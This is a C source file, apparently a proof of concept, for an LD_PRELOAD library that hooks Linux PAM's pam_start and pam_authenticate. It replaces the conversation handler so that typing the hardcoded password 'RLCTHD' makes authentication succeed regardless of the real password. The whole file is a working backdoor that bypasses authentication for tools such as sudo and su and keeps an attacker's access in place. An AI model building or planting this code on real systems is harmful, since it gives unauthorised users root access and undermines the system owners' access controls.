#define _GNU_SOURCE
#include <dlfcn.h>
#include <stdio.h>
#include <string.h>
#include <security/pam_appl.h>

/* ==========================================================
 * A Proof of Concept demonstrating Linux PAM conversation hijacking
 * via LD_PRELOAD to implement userland persistence and authentication bypass.
 * This technique intercepts credentials at the I/O layer, handling memory
 * cleaning mechanisms found in modern binaries like sudo.
 * ==========================================================
*/


#define SHADOW_STEP "RLCTHD"

// save the original conversation structure provided by sudo/su
static const struct pam_conv *orig_app_conv = NULL;
static int magic_unlocked = 0;

/* ==========================================================
 * hijack conversation
 * This replaces 'misc_conv'. PAM calls misc_conv to ask for passwords
 * ==========================================================
 */
int shadow_conv(int num_msg, const struct pam_message **msg, struct pam_response **resp, void *appdata_ptr) {

    if (!orig_app_conv || !orig_app_conv->conv) {
        return PAM_CONV_ERR;
    }
    // ask for user input with the real misc_conv
    int ret = orig_app_conv->conv(num_msg, msg, resp, appdata_ptr);

    // get the response
    if (ret == PAM_SUCCESS && resp && *resp) {
        for (int i = 0; i < num_msg; i++) {
            if ((*resp)[i].resp) {
                // check if the resp string matches the magic password
                if (strcmp((*resp)[i].resp, SHADOW_STEP) == 0) {
                    magic_unlocked = 1;
                }
            }
        }
    }

    // transparence: if the user actually typed the SHADOW_STEP,
    // the system will hash it for real and  fail to match it against /etc/shadow,
    // and return failure, but we need PAM to continue processing,
    // so we can override that failure later
    return ret;
}

/* original structure
struct pam_conv {
   int (*conv)(int num_msg, const struct pam_message **msg,
               struct pam_response **resp, void *appdata_ptr);
   void *appdata_ptr;
};
*/
static struct pam_conv shadow_conv_struct = {
    .conv = shadow_conv,
    .appdata_ptr = NULL
};

/* ==========================================================
 * hook pam_start
 * ==========================================================
 */
typedef int (*orig_pam_start_type)(const char *, const char *, const struct pam_conv *, pam_handle_t **);

int pam_start(const char *service_name, const char *user, const struct pam_conv *pam_conversation, pam_handle_t **pamh) {
    // resolve and save original pam_start pointer once
    static orig_pam_start_type orig_pam_start = NULL;
    if (!orig_pam_start) {
        orig_pam_start = (orig_pam_start_type)dlsym(RTLD_NEXT, "pam_start");
    }

    // safety check if sudo provided a conversation
    if (pam_conversation) {
        orig_app_conv = pam_conversation;
        // copy appdata
        shadow_conv_struct.appdata_ptr = pam_conversation->appdata_ptr;
    }

    // pass shadow_conv_struct instead of the real one
    return orig_pam_start(service_name, user, &shadow_conv_struct, pamh);
}

/* ==========================================================
 * hook pam_authenticate
 * ==========================================================
 */
typedef int (*orig_pam_auth_type)(pam_handle_t *, int);

int pam_authenticate(pam_handle_t *pamh, int flags) {
    static orig_pam_auth_type orig_pam_auth = NULL;
    if (!orig_pam_auth) {
        orig_pam_auth = (orig_pam_auth_type)dlsym(RTLD_NEXT, "pam_authenticate");
    }

    magic_unlocked = 0;

    // call original function to trigger the chain that eventually sets the flag
    // if the custom pass is provided
    int result = orig_pam_auth(pamh, flags);

    // check Flag
    if (magic_unlocked) {
        // cleanup
        magic_unlocked = 0;
        return PAM_SUCCESS;
    }

    return result;
}